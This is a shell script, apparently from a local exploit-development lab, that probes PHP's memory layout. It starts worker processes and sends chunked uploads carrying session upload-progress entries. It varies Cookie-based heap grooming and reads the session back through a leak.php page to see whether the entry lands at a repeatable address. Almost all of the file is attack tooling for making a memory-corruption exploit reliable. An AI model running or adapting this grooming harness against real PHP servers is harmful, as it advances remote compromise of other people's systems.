#!/bin/sh
# Read the upload-progress entry back out of the worker's session, per request shape.
#
# leak.php calls session_start() and var_exports $_SESSION. With .htaccess naming a real
# serialization handler the session survives, and the producer's upload-progress entry shows up
# there with its name and value text: that is the one chunk the producer definitely writes, and the
# one whose neighbourhood the Cookie grooming is meant to reach. Printing it turns "did the shape
# move anything" into a direct read of the entry, and comparing two fresh workers of the same shape
# shows whether the entry sits at a repeatable address.
#
# usage: [BASE=8820] [REPS=2] [GROOMS="0 8 26"] [LENS="16 24 28 31"] sh tmp/lab/progresswatch.sh
set -u
cd . || exit 1
LAB=tmp/lab
DOC=$PWD/$LAB/htdocs
OUT=$LAB/progresswatch.out
: > "$OUT"
NEXT="${BASE:-8820}"
REPS="${REPS:-2}"
GROOMS="${GROOMS:-0 8 26}"
LENS="${LENS:-16 24 28 31}"
PROGNAME="${PROGNAME:-P0123456789ABCDEF}"
PROGVAL="${PROGVAL:-VVVV0123456789ABCDEF}"

# A handler PHP knows, so session_start() succeeds and $_SESSION is filled.
python3 $LAB/mkht2.py "$LAB/prog-spec.json" >/dev/null 2>&1

probe() {
    label="$1"; shift
    port=$NEXT
    NEXT=$((NEXT + 1))
    dir=$PWD/$LAB/pw/$label
    rm -rf "$dir"; mkdir -p "$dir"
    PORT=$port DOC=$DOC N=$REPS TAG="pw_$label" \
        ARGS="-timeout 40s -repeat 1 -path /leak.php -dump $dir -progname $PROGNAME -progval $PROGVAL $*" \
        sh $LAB/fast.sh >/dev/null 2>&1
    first=$(ls "$dir"/00*.html 2>/dev/null | head -1)
    second=$(ls "$dir"/00*.html 2>/dev/null | sed -n '2p')
    if [ -z "$first" ]; then
        echo "NORESP $label port=$port" | tee -a "$OUT"
        return
    fi
    a=$(tr -d '\n' < "$first" | sed -n 's/.*\(SESS=[^<]*\).*/\1/p' | cut -c1-160)
    if [ -n "$second" ] && ! cmp -s "$first" "$second"; then
        drift=DRIFT
    else
        drift=same
    fi
    size=$(wc -c < "$first" | tr -d ' ')
    echo "SHAPE $label size=$size $drift body=[$a]" | tee -a "$OUT"
}

for g in $GROOMS; do
    for len in $LENS; do
        probe "g${g}_l${len}" -chunked -mode mix -cmode progress -size 1048576 \
            -ckgroom "$g" -cklen "$len" -ckurl
    done
done

echo "PROGRESSWATCHDONE" | tee -a "$OUT"
